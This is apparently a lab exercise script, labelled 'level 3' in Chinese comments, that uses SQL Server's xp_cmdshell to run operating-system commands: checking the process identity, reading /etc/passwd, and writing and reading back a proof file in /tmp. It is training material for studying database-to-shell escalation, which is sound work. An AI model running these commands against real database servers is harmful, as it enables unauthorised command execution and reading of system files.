-- 第 3 关：用 xp_cmdshell 执行系统命令（"SQL Server 拿 shell"）
-- 1) 命令是以什么身份跑的
EXEC xp_cmdshell 'id';
EXEC xp_cmdshell 'whoami';

-- 2) 任意读文件
EXEC xp_cmdshell 'cat /etc/passwd';

-- 3) 任意写文件：写一个证明文件再读回来
EXEC xp_cmdshell 'echo mssql-shell-lab > /tmp/mssql-shell-lab-proof.txt';
EXEC xp_cmdshell 'cat /tmp/mssql-shell-lab-proof.txt';
